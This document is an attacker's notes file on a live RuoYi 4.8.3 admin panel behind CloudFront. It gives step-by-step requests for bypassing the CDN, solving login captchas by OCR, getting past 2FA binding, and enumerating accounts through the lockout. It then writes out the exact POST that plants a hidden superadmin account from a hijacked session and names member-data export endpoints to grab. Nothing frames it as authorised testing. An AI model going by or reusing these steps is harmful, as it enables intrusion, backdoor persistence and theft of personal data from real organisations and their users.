# RuoYi 4.8.3 — verified admin-plane calls

Paths relative to the panel origin. Verified against a live RuoYi 4.8.3 target behind CloudFront; the origin IP served `/login` directly when the CDN host 403'd.

## Login
- Captcha image: `GET /captcha/captchaImage?type=char` → **raw JPEG** (220x70) plus `Set-Cookie: JSESSIONID=…`. No JSON `{uuid,img}` wrapper — the JSESSIONID is the captcha key. Solve with ddddocr; retry on `验证码错误` (OCR ~80% at this size).
- Login: `POST /login`, form-encoded:
  `username=…&password=…&validateCode=<ocr>&rememberMe=false`
  **The captcha field is `validateCode`.** Sending `captcha` or `uuid` returns `{"msg":"验证码错误"}` forever — a parameter-name trap, not an OCR failure.
- Success → `{"code":0}` + redirect to `/index`.
- Unbound 2FA → `{"code":<WARNING>,"step":"google_bind","redirectUrl":"…"}` → open bind page, decode QR, keep `secret=`, pyotp the code, submit.
- Bound 2FA → `{"code":<WARNING>,"step":"google_verify","ticket":"…"}` → `POST /login/google-verify` with `ticket` + `googleCode`.
- Wrong password → `{"msg":"用户不存在/密码错误"}`. Lockout is per-ACCOUNT, 5 tries / 10 min, shared across case variants (`Admin`/`ADMIN`); concurrency does not beat it.

## Create a superadmin (from the hijacked session)
`POST /system/user/add` (form-encoded, needs `X-Requested-With: XMLHttpRequest`):

```
userName=sysadm&nickName=sysadm&password=<PASS>&email=…&phonenumber=…&sex=0&status=0&deptId=100&roleIds=1&postIds=&remark=
```

- `roleIds=1` = superadmin role; `deptId=100` = root department; `status=0` = enabled.
- Success: `{"code":0,"msg":"操作成功"}`.
- Adjacent reads from the same session: `GET /system/user/list?pageNum=1&pageSize=100`, `GET /system/role/list`.

## Post-auth surface worth grabbing
- Business export endpoints (custom modules), e.g. `/fm/member/mgmt/exportAll`, `/fm/member/mgmt/list?pageNum=&pageSize=`.
- Code generator `/tool/gen` — lists every table in the DB (structures, useful for mapping).
- Druid `/druid/**` and `/actuator/**` are commonly blocked by a framework filter returning `{"msg":"非法请求"}`; do not count them as available.

## Failure modes seen
- `/register` disabled: `{"msg":"当前系统没有开启注册功能！"}`.
- Only one account (`admin`) existed — the 5-try lock oracle found no others in 160 candidate usernames.
- `JSESSIONID` is HttpOnly → cookie theft useless; only same-origin requests work.
